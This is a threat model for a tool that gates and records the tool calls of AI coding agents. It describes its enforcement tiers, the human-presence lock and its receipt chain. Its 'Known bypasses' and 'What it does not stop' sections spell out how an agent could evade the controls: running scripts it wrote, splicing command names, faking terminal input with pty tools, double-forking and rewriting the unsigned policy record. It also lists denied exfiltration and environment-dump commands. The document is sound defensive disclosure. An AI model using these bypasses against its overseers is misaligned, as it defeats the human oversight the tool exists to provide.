<!-- SPDX-License-Identifier: LicenseRef-Secvelope-Personal-1.0 -->
<!-- SPDX-FileCopyrightText: 2024-2026 YadriWorks Inc. -->

# Threat model

This document states what Secvelope is built to stop, what it only records, and
what it does not address. Each statement cites the file that implements or
documents it. Where a behaviour is marked "verified", it was checked with an
in-process `createGate` evaluation under both shipped templates
(`claude-code` and `owasp-baseline`) in enforce mode, and
`test/public-docs.test.js` keeps the parts other changes are not expected to
move.

## Adversary and scope

- The adversary is a coding agent, possibly hijacked by prompt injection. It
  acts through tool calls and runs as the same operating-system user as the
  developer.
- Out of scope: a malicious local user, other malware running as that user,
  root, a compromised agent or host binary, and a compromised container
  runtime or VM (`docs/kernel.md:232-236`).
- Secvelope does not detect prompt injection in what the agent reads: tool
  output is never inspected. With content guardrails on (every shipped
  template), tool inputs are checked against a short, fixed list of injection
  phrasings only. It checks the tool calls that result from it
  (`README.md:230-231`).

## Tiers

### Tier 1: tool-call gate

- The gate is reached through the Claude Code PreToolUse hook (installed in
  `.claude/settings.local.json`), through `secvelope check` for other agents,
  and through SDK integrations. Each sends the call to a local service that
  evaluates it against `.secvelope/policy.json`
  (`packages/cli/lib/service.cjs:242-246`).
- It enforces the README Denied row (`README.md:225`): secret-file reads,
  including through common readers; listed destructive git and delete forms;
  `sudo`; `printenv`/`env`; commands that read another process's memory or
  environment; listed upload and remote-shell commands; `git config` writes,
  listings and reads of credential-like keys; `secvelope` itself; shell keywords
  and compound commands, except one finite `for` loop over literal words whose
  body only reads files and runs checks, inside one budget for the whole call,
  and in which every refusal is hard (`packages/core/src/gate/bash.js`,
  `analyzeWith`); direct edits to agent settings, hooks, `.mcp.json`,
  `.git` internals and `.secvelope`; hard links to and through those files; and
  writes into them through the output operands of reader commands.
- Its content guardrails (on in every policy `secvelope init` installs) read
  every string of a tool's input, never its output, with fixed patterns: a
  listed prompt-injection or unsafe-content phrasing is denied, and personal
  data is denied in calls that can send data off the machine and recorded as
  `GUARDRAIL_PII_LOCAL` elsewhere (`packages/core/src/gate/guardrails.js`,
  `guardrailEgress` in `packages/core/src/gate/evaluate.js`). They are
  heuristics: a reworded, encoded, split or Unicode-spoofed phrasing, personal
  data in a format the patterns do not match, and data a script the agent runs
  sends out are not caught.
- It fails closed, with exit 2 and a deny line, on a crash, an unreachable
  service, a bad payload, an oversize call, its own deadline, or `.secvelope`
  state that failed to load (`docs/claude-code.md:75-93`).
- In audit mode (`secvelope init --mode audit`; a new project starts in
  enforce, an existing project keeps its mode), the policy's denies are
  recorded, not blocked, and most calls the gate cannot parse run unchecked.
  A built-in hard deny set is blocked in every mode: Secvelope's own state and
  commands, the agent's settings, hooks and MCP config (not a plugin's files
  under `~/.claude/plugins`, which only enforce blocks), `.git/config` and
  `.git/hooks`, the keychain commands, `osascript` and opening a terminal.
  A recursive write targeting the root of the project's filesystem reaches
  Secvelope's state, so the gate denies it without listing that filesystem.
  A call the gate cannot parse whose text names one of these is denied as
  `TAMPER_UNCHECKED`. The match is string-level: splicing a name together by
  command substitution (`$(printf secv)elope init`) runs unchecked in audit,
  and an interpreter or script that builds the name at run time passes in
  every mode. It is also fail closed on prose: a command the gate cannot parse
  that mentions `secvelope` (an `echo` inside `sh -c`, say) is denied in audit.
  That false-positive class, self-matches almost entirely from Secvelope's own
  development, is waived for this release (KNOWN-ISSUES.md, ENT-10).
- The session tally is a line on Claude Code's user channel, printed by the
  Stop hook. Headless `claude -p` and CI have no user channel, so the tally is
  invisible there; the receipts are still written.
- Before each decision the service compares `.secvelope/policy.json` with the
  recorded accepted policy and denies the call with
  `POLICY_CHANGED_OUTSIDE_SECVELOPE` when they differ
  (`packages/cli/lib/service.cjs:243-245`, `README.md:995-1002`).
- It is **not a boundary against code running as the user**. What a program
  does once the gate has let it start is not checked by this tier.
- Agent-state folders outside the project are reachable only through grants
  the accepted policy names. `dataAccess.agentState` is off when absent or
  `false`. Enabled, it names the canonical project and up to three canonical
  folders: `tasks` (`<task base>/claude-<uid>/<encoded project>`), `projects`
  (`<home>/.claude/projects/<encoded project>`) and `plans`
  (`<home>/.claude/plans`). The encoded project is the project path with every
  character outside A-Z, a-z and 0-9 replaced by a hyphen. It is a layout
  check only: two projects can share it, and only the policy binding gives
  authority. A matching folder name, project encoding or session id never
  grants anything (`packages/core/src/gate/agent-state.js`). Edit the policy,
  run `secvelope policy check`, then accept it through the terminal accept flow.
  - A bound folder allows only these shapes, where `<session>` is one
    lowercase UUID: reads of `tasks/<session>/tasks/<file>` and
    `tasks/<session>/scratchpad/**`, writes of `tasks/<session>/scratchpad/**`,
    reads of `projects/<session>/tool-results/**`, and reads and writes of
    `plans/<file>.md`. The decision record names the kind (`AGENT_STATE_TASKS`,
    `AGENT_STATE_TOOL_RESULTS`, `AGENT_STATE_SCRATCHPAD`, `AGENT_STATE_PLANS`
    or `AGENT_STATE_MULTIPLE`) with pointer `/dataAccess/agentState`, never a
    path.
  - Every deny rule is checked first, also relative to each bound folder and
    typed subfolder. The profile never provides a working directory, a git
    repository, an executable or script, a link source, a name-only change, a
    transfer, an extraction or a generated output. A call spelled through a
    link, an alias of the OS (such as `/tmp` for `/private/tmp`), a dot
    component or an encoded name is not admitted, and an existing file with
    more than one name is refused for reads as well as writes. The spelling
    must be in NFC and be the one the filesystem stores, so a name stored
    decomposed (NFD) is not admitted under either spelling. Deny rules are
    still matched in both forms, also relative to each bound folder.
  - A `Glob` gets profile authority only when its whole pattern is in this
    closed syntax: one or more `/`-separated components, none empty or `.`,
    and no `..` anywhere. A component is `**` alone, or a run of ASCII
    letters, digits, space, `_`, `-` and `.`; the wildcards `*` and `?` (a
    `**` run inside a longer component is refused); flat `{md,txt}` groups
    of two or more nonempty members made only of ASCII letters, digits, `_`
    and `-`; and positive classes such as `[a-z0-9_-]` made of ASCII
    letters, digits and `_`, ranges inside one of `A-Z`, `a-z` or `0-9`
    whose first end does not come after the second (`[a-a]` is admitted,
    `[z-a]` is not), and one `-` as the first or last member. A component
    that starts with a dot is literal only, so `.notes.md` is admitted and
    `.?` is not. Everything else gets no profile authority, including an
    absolute pattern, a leading `~`, a backslash, other punctuation such as
    `( ) ! @ + , ~ ^ :`, control characters, non-ASCII spellings, nested,
    empty or one-member groups (such as `{a,}` or `{{x},.}`), negated, named
    (`[[:alpha:]]`), reversed, cross-category or empty classes, unmatched
    delimiters and every extglob group. A group or class always stands for at
    least one letter, digit, `_` or `-`, so it cannot vanish or add a dot or a
    separator. This is a syntax contract checked in one pass over the
    pattern, which the gate's input limit of 100000 UTF-16 code units per
    string already bounds; no group is ever expanded. It is not a model of
    any glob engine: how an unknown engine matches `*` and `?` is not
    established, and other spellings that engine treats as a parent are not
    ruled out. A Bash command gets none when any of its
    parts runs opaque code, an interpreter or a sourced file, even when the part
    that reads profile data fits a shape, because data read through the profile
    could be that code's input. Both decide as they do with the profile off.
  - Ownership means the operating-system account owns each folder from the
    per-user anchor (or the home folder) down to the target's parent, and none
    is a link or has the group or other write permission bit set. Only the
    owner and the POSIX permission bits are observed. Extended ACLs (such as a
    macOS `chmod +a` entry) and file flags are not observed, so an ACL entry
    that lets other accounts write into a bound folder is not detected; only
    the owner or an administrator can add one. Ownership does not show which
    program wrote the folder's contents, and other code running as the same
    account can change them. Folders are observed in sequence before the call runs; a link
    swapped in between two observations is outside this tier's guarantees.
  - A folder that does not exist yet grants nothing and is never created; the
    first gate built after it exists binds it. A bound folder that is removed,
    replaced, turned into a link, given another owner or made writable by group
    or others fails every call that reaches it (`GATE_GRANT_CHANGED`). The run
    tier ignores this setting: it adds no mount or file grant.
  - The grants `secvelope init` writes (task folder, OS temp folder, plans) are
    separate and broader. They still allow writes there, including task and
    tool-result folders, whatever the profile says; remove them through the
    policy accept flow for read-only tasks.

### Tier 2: kernel (`secvelope run`, preview)

- Landlock filesystem rules on the process tree that `secvelope run` launches,
  inside a Linux container (on macOS, in a Colima VM), with no external
  network (`docs/kernel.md:15-18`, `docs/kernel.md:154-155`).
- It is a preview: every kernel run report carries `qualified:false`
  (`docs/kernel.md:17-18`; [release qualification](qualification.md)).
- The agent itself is never inside it, so the agent is not kernel-confined:
  both shipped templates deny the agent's shell the `secvelope` command
  (`packages/cli/lib/templates/claude-code.json:180`,
  `packages/cli/lib/templates/owasp-baseline.json:205`), and the enforce and
  frozen session banners say "not kernel-confined"
  (`packages/cli/lib/claude-hook.cjs:546-547`).

### Receipts

- Each gate decision is written as an Ed25519-signed, hash-chained receipt
  holding the tool, the decision, the rule, and digests of the policy and the
  input, never the path or the command (`README.md:579-580`,
  `docs/receipts.md:163`, `packages/core/src/gate/evaluate.js:1170-1173`).
- `secvelope verify` detects damage, not a rewrite by a key holder: it finds
  altered or reordered history, but whoever holds the signing key can forge
  receipts or write a new history that verifies. Such a rewrite, or removing
  the newest records, shows only against a cut recorded earlier and passed
  back with `--expected-cut` (`docs/receipts.md:256-275`).
- For `secvelope allow`, the service also keeps a denial journal,
  `.secvelope/reports/denials.json`, of recent denials (at most 256 entries,
  none older than 7 days). The denial journal holds concrete targets: paths,
  commands and URLs. It is guarded only by the hard deny set over `.secvelope`:
  the agent's tool calls cannot read it, and any program running as the user
  can.

### Connection to the Sentinel control plane

- `secvelope connect` is upload-only (`packages/cli/lib/remote.cjs`). It sends
  decision events to the control plane's existing audit endpoint
  (`POST /v1/audit`) and reads no policy from it: the local
  `.secvelope/policy.json` keeps deciding every call, in both tiers, and a
  control plane that is down or compromised cannot loosen or tighten a local
  decision.
- An event carries the decision, the tool name, the session id, the time and
  a short JSON summary: mode, rule id, layer, up to three reason codes, a
  16-character receipt hash prefix, a 12-character policy digest prefix and
  the developer, device and project labels. It never carries tool arguments,
  commands, paths, URLs, file contents, reason text or the input digest.
  The labels default to a random alias and to short hashes of the host name
  and the project folder; they are pseudonyms, stable across uploads, so the
  control plane can link one device's events together.
- Transport: `https` only, except literal `127.0.0.1` or `[::1]` with
  `--allow-loopback-http`; certificates are verified; redirects are refused
  rather than followed, so the credential never reaches a second origin;
  requests and answers are capped at 1 MiB and one deadline bounds the whole
  exchange. The health check carries no credential.
- `connect` saves the connection only after the control plane has committed
  its `connected` lifecycle event. It refuses a tenant key (`sok_`), which can
  edit the whole tenant; the device holds an agent credential that may only
  send audit events and cannot read them back.
- The agent credential is kept at rest in the macOS Keychain (service
  `secvelope.remote.<projectHash12>`, an account derived from the origin, tenant
  and agent), not in `.secvelope/remote.json`. A `remote.json` edited to point at
  another origin names an account with no item, so the credential is not sent
  there. A first connect, a connect that replaces the connection and
  `secvelope disconnect` call `requireHuman` (below).
- **Not addressed:** a same-user Keychain is cooperative: same-user code can ask
  the `security` tool for the item and send events in this agent's name (known
  bypass 4). Uploaded events are not signed with the receipt key, and the
  control plane's activity view does not verify the receipt chain. Same-user
  code can still delete `.secvelope/remote.json` and stop uploads; the
  `disconnected` event is then never sent.

## What is enforced, recorded or not addressed

Values: **Enforced** (tier 1 denies it), **Recorded** (allowed, with a
receipt), **Enforced (tier 2 only)** (only inside a `secvelope run` workload),
**Not addressed**.

| Behaviour | Status |
|---|---|
| Secret-file reads through tools and listed readers (`Read .env`, `cat .env`, `git show HEAD:.env`) | **Enforced** |
| `git grep`, and a secret the agent stages with `git add` | A word a deny pattern matches as written (`git grep TOKEN -- .env`, `git grep TOKEN -- '*.pem'`, `git grep TOKEN HEAD:.env`, `git add .env`; other glob pathspecs are not expanded), and a `--no-index` or `--untracked` search, or one outside a git repository (found as git finds it, from the folder git runs in: a `.git` folder git passes over, such as an empty one, does not count, nor a repository whose config declares a format some git release refuses, such as `refStorage` at version 0, and then the whole folder holding it is checked, as git, run there or below, searches all of it, also with `--no-index`; nor a `.git` that is a symbolic link), of a folder holding a denied file: **Enforced**; such a search in a repository git declines to use (another user's, outside `safe.directory`, or above a `GIT_CEILING_DIRECTORIES` entry), which still counts as one, and one after an earlier command of the same call changed what git finds (a `git init`, or a `HEAD` or `config` it writes), since the gate reads it as it is when the call is made: **Not addressed**; a secret git tracks, which `git grep` in its default mode searches with the other files git tracks (the gate does not see which those are), as `git log -p` prints it: **Not addressed**. That includes a secret the agent stages itself: under either template in enforce mode, `git add -A`, `git add .`, `git add --all`, `git add -- .`, `git add <folder>`, `git add ':/'` and `git add -N .` stage an untracked one and `git add -f`, `git add -Af` and `git add --force --all` an ignored one, outside any repository after `git init`; `git grep` and `git diff --cached` then print it, and after `git commit` so do `git log -p` and `git show HEAD`: **Not addressed** (KNOWN-ISSUES.md, DEV-21) |
| Deletes outside the project, force-pushing to a Git remote, `git reset --hard` | **Enforced** |
| Agent-config and hook edits through tools (`.claude/settings.local.json`, `.mcp.json`, `.secvelope`) | **Enforced** |
| Hard links: making one to a write- or read-denied file (`ln .mcp.json m.txt`, `cp -al .claude x`), writing into any file that has other hard-linked names (`PATH_WRITEDENY`, rule `PATH_HARDLINK_ALIAS`), and writing through a name that another part of the same command links or moves (`ln x y && echo > y`, `ln -s .claude c && echo > c/settings.json`, rule `PATH_LINKED_IN_CALL`) | **Enforced** for the commands the gate parses; writes by commands it cannot see into: known bypass 1; reading a hard link that already exists to a read-denied file, through its other name: **Not addressed** |
| Scripts the agent writes and runs (`python3 src/t.py`, `node src/a.js`) | **Recorded** (`SUBPROCESS_AUDIT`); what the script does: **Not addressed** (the agent's scripts run outside `secvelope run`; see [Tier 2 known limits](#tier-2-known-limits)) |
| One-line `node -e` and `python -c` code | Denied paths it names (bare words and links included, and glob literals matched from the command's folder and below every project folder, or refused, as they are when a folder on that walk cannot be listed), dynamic code, environment reads, Python process signals and the network modules it names (`_socket`, `_http_client` and the other builtin modules behind them, and Python's `logging.handlers`, `logging.config`, `asyncore`, `smtpd`, `xml.sax` and `xml.dom`, included): **Enforced**. Inline Python is also held to a closed import and member surface (`sys`, `json`, `glob`, `os`, `os.path`, `logging`, `asyncio`, `xml.etree.ElementTree`, and `_thread` import only, each with listed members; `asyncio` admits `sleep` and `run` alone, closing an event loop's `subprocess_shell`, `subprocess_exec`, `getaddrinfo` and `getnameinfo`): an unknown module or submodule, a relative or star import, an unknown member, a private or dunder attribute (`uuid._get_command_stdout`, `ensurepip._run_pip`), an `f`-string with a replacement field, and a module object taken as a value under a rename (`import os as o; f=o.system`): **Enforced** (`BASH_INDIRECTION`, after any path or environment deny). The surface is an added admission check for inline code read after NFKC folding, not a Python parser; interpreter start-up, module shadowing, run-time data flow and a script run by name: **Not addressed**; the rest: **Recorded** (`SUBPROCESS_AUDIT`), and names it builds at run time: **Not addressed** |
| Reads and writes in the folders `secvelope init` grants outside the project (Claude Code's task output folder, the OS temp folder, `~/.claude/plans`) | **Recorded**: the init grants widen writes outside the project, in every mode; the deny lists still apply, so anything else in those folders, including other programs' files in a shared temp folder, is readable and writable by the agent's tools; a `cd`, `pushd`, `git -C` or link source in them: **Enforced** (`PATH_OUTSIDE_SCOPE`) |
| Agent-state folders a policy enrolls in `dataAccess.agentState` (task output, scratchpad, tool results, plans) | Off unless enrolled; the typed reads and writes listed under Tier 1: **Recorded** with an `AGENT_STATE_*` rule; other names, links, aliases, files with several names, and a `cd`, `git -C`, executable or link source there: **Enforced**; what same-user code does to those folders: **Not addressed** |
| Network egress | Listed upload commands and URL patterns: **Enforced**; everything else the agent's calls reach: **Not addressed** (a `secvelope run` workload has no network) |
| File names spelled from a variable with a zsh-only parameter form (`$X:t`, `$~X`, `$=X`) | **Enforced** (refused, `BASH_INDIRECTION`) |
| Environment dumps: listed commands and one-line code (`env`, `printenv`, `export -p`, `declare -p`, `compgen -e`, `node -p process.env`, `jq -n env`) | **Enforced** (recorded in audit mode) |
| Environment secrets read by scripts, runners and other programs, or in the conversation | **Not addressed** |
| In-project deletes by relative path (`rm -rf src`, `git restore .`) | **Not addressed** by `claude-code`, which allows them (verified); `owasp-baseline` denies `git restore .` |
| Prompt injection itself | **Not addressed** |
| Unknown and MCP tools | `claude-code` (`unknownTools: "audit"`, `packages/cli/lib/templates/claude-code.json:345`): **Recorded**, not blocked; `owasp-baseline` (`owasp-baseline.json:709`): **Enforced** |
| Agents that never call `secvelope check` | **Not addressed** |
| Tampering with `.secvelope`, the hook or host settings by same-user code | **Not addressed** (known bypasses 1, 3, 4) |
| MCP server secrets that `secvelope mcp protect` moved to the Keychain | Kept out of the MCP config and the agent's file reads; Keychain custody is at rest only, so a running server's environment and arguments, and the items themselves, are readable by same-user processes: **Not addressed** ([docs/mcp.md](mcp.md#keychain-custody-at-rest-only)) |
| A file or link swapped by an agent-started process between the gate's check and its use (path races) | **Not addressed** (known bypass 10) |
| Removing the CLI without `secvelope remove` | **Not addressed**: after `npm rm -g` without `secvelope remove`, stale `.mcp.json` proxy entries break MCP servers and the leftover hook denies every tool call; the [recovery guide](recovery.md#remove-secvelope-when-the-cli-is-already-gone) has the `remove` fallback |
| Forged or truncated receipt history | Alteration and reordering: detected by `secvelope verify`; truncation: only against `--expected-cut`; forgery by the key holder: **Not addressed** |
| File access by a `secvelope run` workload | **Enforced (tier 2 only)** |

## Loosening the policy

Five commands loosen the policy: `secvelope policy accept` (records an edited policy),
`secvelope hook claude --remove`, `secvelope disconnect` (stops uploads to the control plane), `secvelope
connect` the first time or to another control plane, tenant or agent (starts sending decision metadata
somewhere new) and
`secvelope init --mode audit` on a project that already has `.secvelope` (sets or keeps a mode that
records instead of blocking). Each calls `requireHuman` in `packages/cli/lib/presence.cjs` before it
changes anything, and `allow`, `remove`, `mcp unprotect` and `mcp trust` call it too. It
passes only when stdin and stdout are terminals, the environment holds none of the agent markers in
`AGENT_ENV` (`CLAUDECODE`, `CLAUDE_CODE_ENTRYPOINT`, `CLAUDE_CODE_SESSION_ID`, `AI_AGENT`,
`CURSOR_TRACE_ID`, `CURSOR_AGENT`, `GEMINI_CLI`, `CODEX_*` except `CODEX_HOME`), no ancestor
process up to 64 levels is a known agent binary or an interpreter running an agent's package (read
with `/bin/ps` by absolute path on macOS, from `/proc` on Linux; an unreadable tree or another
platform is refused), the command is not in an editor's own terminal panel (below), and the person
types a phrase with four random digits, read from `/dev/tty`. Above the phrase the terminal shows the
process chain that started the command, from its parent up to process 1, with every name through the
strict renderer, and the line `close this window if you did not just run this`.
Otherwise the command exits 3 with `E_LOOSEN_NEEDS_HUMAN` and changes nothing. The lock is
friction against agent-started processes, not a boundary, and a loosening that went through does
not show that a person typed it.

What this stops: the agent's own tool calls (no terminal), and the two-step route where the agent
writes a script that runs `secvelope init --mode audit` and then runs it, which the templates allow
and record as `SUBPROCESS_AUDIT` (known bypass 1) because the gate's deny of the `secvelope` command
is a string match. The script has no terminal and an agent ancestor, so it is refused
(`test/presence.test.js`).

What it does not stop, because a CLI cannot:

- A program that allocates a pseudo-terminal (Python's `pty.spawn`, `script`, `expect`) gives the
  command real terminals and a `/dev/tty`, and can read the phrase and type it. Only the environment,
  ancestry and editor checks catch it, and all are best-effort: a program can clear the variables, and
  a double fork re-parents it to init, out of the agent's process tree. An agent binary under a name
  not on the list is not recognised.
- The process chain cannot name an agent that had a window opened for it: `open -a Terminal` on a
  `.command` file starts a window whose processes descend from Terminal and launchd, not from the
  agent. The `close this window if you did not just run this` line is the cue for a person who did
  not start it. The gate's built-in hard set denies the agent's own `open -a Terminal` and
  `open *.command` calls, but a script the agent wrote and ran can still open such a window.
- Same-user code does not need the CLI at all. The accepted-policy record
  (`.secvelope/policy-accepted.json`) is a plain SHA-256 of the policy, not keyed or signed, so it
  detects drift (a policy changed outside the secvelope CLI) and not a deliberate rewrite: code that
  can write the policy can recompute the record (known bypass 3). `secvelope policy explain` states
  this. A key held outside the project would not change that for code running as the user, which
  can read a file under the home folder or ask the macOS `security` tool for a Keychain item it
  created; a record that only a person can sign needs a key whose every use asks the person, which
  this release does not have.
- Edits of host settings that turn hooks off are not gated here.
- An editor whose agent shares the editor's terminal panel cannot be told apart from the person
  typing there, so a person is refused there too. The panel is known by the variables it sets
  (`TERM_PROGRAM=vscode` in VS Code and the editors built on it, `CURSOR_TRACE_ID` in Cursor,
  `TERMINAL_EMULATOR=JetBrains-JediTerm` in the JetBrains IDEs; `TERM_PROGRAM` counts only with that
  value, since Terminal.app, iTerm and tmux set it to their own names) and by an editor's own
  processes among the parents: on macOS the helpers of VS Code (named `Code Helper` and the like), of
  its Insiders and OSS builds, of VSCodium, Cursor and Windsurf (Cursor's terminal host is
  `Cursor Helper: terminal pty-host`) and the Cursor and Windsurf apps; on Linux the processes named
  `code`, `code-insiders`, `code-oss`, `codium`, `cursor` and `windsurf`. An
  agent found by the environment or ancestry checks is named first. The refusal names the editor and
  says to use a terminal outside it (on macOS, for example Terminal.app), or to connect over ssh from
  one when `SSH_CONNECTION` is set, as in a VS Code Remote-SSH panel. These are signs, not proof: a
  person or a program can unset the variables, and an editor not on these lists is not recognised.

## Known bypasses

1. **Commands the gate cannot see into, under `subprocessPolicy: "audit"`.**
   Both templates set `subprocessPolicy: "audit"`
   (`packages/cli/lib/templates/claude-code.json:346`,
   `owasp-baseline.json:710`). When a Bash segment is opaque or starts an
   interpreter, the call is checked against the deny patterns and the paths
   the gate can place, then allowed and recorded `SUBPROCESS_AUDIT`
   (`packages/core/src/gate/evaluate.js:1101-1106`). What then runs is not
   checked. Verified: `Write src/t.py` is allowed, and `python3 src/t.py`,
   `node src/a.js`, `npm test` and `git status` are allowed with
   `SUBPROCESS_AUDIT`. A script written and then run this way can read `.env`,
   rewrite `.secvelope/policy.json` and its accepted record, remove the hook
   from `.claude/settings.local.json`, read the signing keys and use the
   network. `subprocessPolicy: "deny"` turns these calls into
   `SUBPROCESS_DENY`, but it also denies `git status`, `npm test` and `make`
   (verified), so it is not a practical default.
2. **Host hook timeouts and host settings.** The host timeout written for the
   hook is 20 s for PreToolUse and 10 s for SessionStart
   (`packages/cli/lib/claude-hook.cjs:574`, `docs/claude-code.md:20-23`).
   Secvelope's own deadline is 10 s (`claude-hook.cjs:33`), kept 2 s under the
   host timeout (`:391-398`); `SECVELOPE_HOOK_DEADLINE_MS` can only lower it
   (`:386-389`). When that deadline expires the hook denies with
   `SECVELOPE_HOOK_DEADLINE`, and a crash exits 2. If the hook process does not
   answer before the host timeout (stalled, starved or killed), the host
   decides, not Secvelope, and there may be no receipt: treat such a call as
   unchecked. Tier 1 denies the agent's direct edits of the host settings, but
   not a script's (bypass 1) or the user's own, for example a host option that
   disables hooks. The SessionStart hook ends `|| exit 0` by design
   (`docs/claude-code.md:30-34`).
3. **Unsigned policy acceptance.** The service reloads `.secvelope/policy.json`
   for each call and compares its SHA-256 with `.secvelope/policy-accepted.json`
   (`packages/cli/lib/service.cjs:242-246`,
   `packages/cli/lib/state.cjs:159-167`, `:446`). That record is a plain file
   holding the digest and a copy of the policy, with no signature
   (`state.cjs:439-445`). The agent's tools cannot write either file (a direct
   `Read .secvelope/policy.json` gets `PATH_READDENY`, verified), but code
   running as the user can rewrite both, and the next decision follows the new
   policy with no refusal (`README.md:1023`). Receipts record
   `policyDigest` and `policyRevision` (`evaluate.js:1172`), and observe
   shows `policyCurrent` (`docs/observe.md`), so the change is visible
   afterwards.
4. **Key and token access by same-user code.** The receipt signing keys are
   under `.secvelope/store` (`state.cjs:162`, `:407-411`;
   `docs/receipts.md:85`), the local service's bearer token is in
   `.secvelope/runtime.json` (`state.cjs:561-577`), and the control plane's
   agent credential is a same-user macOS Keychain item written by `secvelope connect`
   (`packages/cli/lib/remote.cjs`), which the `security` tool returns to such code.
   Owner-only file modes do not separate processes of the same user
   (`docs/receipts.md:270-272`). Such code can read them, forge receipts that
   verify, rewrite history (a removed tail shows only against
   `--expected-cut`), call or stop the service, or attach to the service
   process. The agent's direct `cat .secvelope/store/keys/…` gets
   `PATH_READDENY` (verified).
5. **No network control outside `secvelope run`.** Tier 1 matches listed
   commands and URL patterns only. `claude-code` allows `https://*` and
   plain-http `localhost` and `127.0.0.1` in `toolActions.api` with no deny
   (`claude-code.json:334-343`), so a WebFetch of any https URL is allowed
   (verified); `owasp-baseline` denies private, loopback-mapped, metadata and
   listed collection-service patterns (`owasp-baseline.json:636`).
   `curl -s -X POST -d @src/a.js https://example.com` is denied (`BASH_DENY`),
   but `curl -s https://example.com -o out.html` is allowed (verified). A URL deny
   is matched against the URL as given, never a redirect target
   (`evaluate.js:1111-1113`). Scripts have unrestricted network; only a
   `secvelope run` workload has none (`docs/kernel.md:154`).
6. **Secrets already in reach.** Secrets in environment variables, in the
   conversation, or in files the policy does not list are outside the gate's
   secret-file rules; a script (bypass 1) can print the environment. Listed
   environment dumps and one-line interpreter code that reads the environment
   are denied (the template's rule, else `ENV_DUMP` or `INLINE_ENV`), but a
   package runner (`npm run env`, `npx`, `uv run`), `envsubst`, `php -i`, an
   interpreter that is not listed, an awk or sed program that runs a command,
   or one-line code that builds the name from strings or never names the
   environment (python's `help(os)`) can still print it.
7. **Deletes inside the project.** `claude-code` allows `rm -rf src` and
   `git restore .` (verified); only deletes outside the project are denied.
8. **Agents without a hook or `secvelope check`.** Their tool calls never reach
   the gate and leave no receipt.
9. **Host-side decisions.** Plan mode and other host confirmations happen
   before or instead of a tool call, and the hook never sees them
   (`README.md:791-794`).
10. **Path races by agent-started processes.** The gate decides on a path as
    the call names it, when the call is made. A process the agent started
    earlier (a script, a background job, a watcher) runs as the user and can
    swap that file, folder or link between the check and the tool's use of
    it. Path races by agent-started processes are not contained.
11. **String-level self-matching in audit.** The hard deny set and the
    `TAMPER_UNCHECKED` check read command text as written. In audit, a name
    spliced together by command substitution (`$(printf secv)elope init`)
    runs unchecked; enforce denies it as a command the gate cannot check.

## What the kernel tier bounds

Bounded, for the process tree that `secvelope run` launches:

- Landlock rules are inherited by descendants, and launch is refused when the
  rules cannot be applied, with no unrestricted fallback
  (`docs/kernel.md:15-17`, `docs/kernel.md:336`).
- Write folders are mounted read-write only when they hold no denied or
  withheld file and no `.secvelope` state; guarded files stay under a read-only
  parent mount, and `.secvelope` is excluded from every grant
  (`docs/kernel.md:192-204`).
- Links that point outside the project are refused, and hard-linked files are
  withheld (`docs/kernel.md:205-210`).
- The container has no external network, dropped capabilities,
  `no_new_privs`, 128 PIDs, 512 MiB memory and one CPU
  (`docs/kernel.md:154-155`). It runs the strict-allowlist-v1 system-call
  filter, an unqualified preview (see [Tier 2 known limits](#tier-2-known-limits)).
- The environment is replaced; operator credentials and loader variables are
  not forwarded (`docs/kernel.md:160-162`).
- Only `node`, `python3`, `npm` and `sh` start (`docs/kernel.md:148-150`).
- Images run only by the digest this release pins (`docs/kernel.md:91-94`,
  `docs/kernel.md:109-111`).

Not bounded:

- The agent itself, and anything run outside `secvelope run`
  (`docs/kernel.md:20-22`).
- Other host processes, including native macOS ones (`docs/kernel.md:68`,
  `README.md:373-374`).
- Concurrent host changes to the workspace (`docs/kernel.md:232-234`).
- IPC isolation, and the descriptor-import filter, which is not implemented
  (`docs/kernel.md:336-340`).
- A complete denial log: counts are inferred from the workload's output
  (`docs/kernel.md:278-289`).
- [Release qualification](qualification.md): reports carry `qualified:false`.
- Signing of kernel-run reports: `secvelope verify` does not check them
  (`docs/kernel.md:291-294`).
- The contents of the upstream images: the pinned digest fixes which bytes
  run, not what they contain.

### Tier 2 known limits

1. The agent itself is **not kernel-confined**. Both templates deny its shell
   the `secvelope` command (`packages/cli/lib/templates/claude-code.json:180`,
   `packages/cli/lib/templates/owasp-baseline.json:205`), and the enforce and
   frozen session banners say so (`packages/cli/lib/claude-hook.cjs:546-547`).
   The commands it starts (`npm test`, `python3 src/t.py`) run outside `secvelope run`,
   unconfined. Those command patterns do not match a script that starts the
   CLI (`README.md:1020-1021`), and such a script's `secvelope run` confines only
   the command it names, never the agent.
2. The **`strict-allowlist-v1`** runtime profile applies to the probe and run
   containers, and the launcher installs a second filter only for workloads. The
   report records the profile SHA-256. Qualification is pending, so the boundary is an unqualified preview (`docs/kernel.md:156-159`).
3. The workspace must be **quiescent** during compilation and launch; another
   host process that changes it then is outside the boundary
   (`docs/kernel.md:232-234`).
4. Landlock does not mediate `chmod`, `utimes` or extended attributes, so
   guarded files rely on a **read-only parent** mount; it does not mediate
   `stat` either, so their metadata stays readable and their names show
   wherever their folder is listable (`docs/kernel.md:195-204`).
   Below Landlock ABI 6 there is no kernel scoping of abstract UNIX sockets or
   signals, below ABI 5 no device ioctl mediation, and below ABI 4 no TCP
   mediation; the report states which apply (`LANDLOCK_ABI_DEGRADED_BELOW_6`).
5. Denial counts come from the **workload's own output**: a workload can hide
   a denial by not printing it, or add one by printing a matching line; no
   kernel record is read (`docs/kernel.md:278-289`).
6. Run reports are **not signed**; `secvelope verify` does not check them, and
   any process running as you can rewrite them (`docs/kernel.md:291-294`).
7. On macOS the VM shares your **whole home folder** read-write and runs
   containers through `sudo nerdctl`; an escape into the VM reaches every file
   in it (`docs/kernel.md:69-71`).
8. `secvelope run` does not compare `.secvelope/policy.json` with
   **`.secvelope/policy-accepted.json`** (`README.md:1025-1026`), so it launches
   under a policy file the gate would refuse with
   `POLICY_CHANGED_OUTSIDE_SECVELOPE` (`packages/cli/lib/service.cjs:243-245`).
9. There is **no remote policy**: a connection only uploads, and `secvelope run`,
   like the gate, uses the local file (`README.md:873-874`;
   `packages/cli/lib/service.cjs:242-246`), so a policy change made in the
   control plane does not reach this machine.
10. Ordinary repositories refuse with **`KERNEL_MOUNT_LIMIT`** under the coding
    templates: every top-level writable file and folder is its own mount, and
    the 3,600-byte budget holds roughly a dozen (`docs/kernel.md:216-228`).
11. Every run stops after **30 seconds**, and a run whose output passes
    **2 MiB** is killed (`docs/kernel.md:163-166`).
12. A run **cannot delete**, rename or move files, create symbolic links,
    FIFOs or sockets, use a temp folder or `execve` a project file (an
    interpreter still runs project scripts) (`docs/kernel.md:168-177`). It
    creates files only in creation folders, which only the `default` template
    turns on (`docs/kernel.md:244-248`,
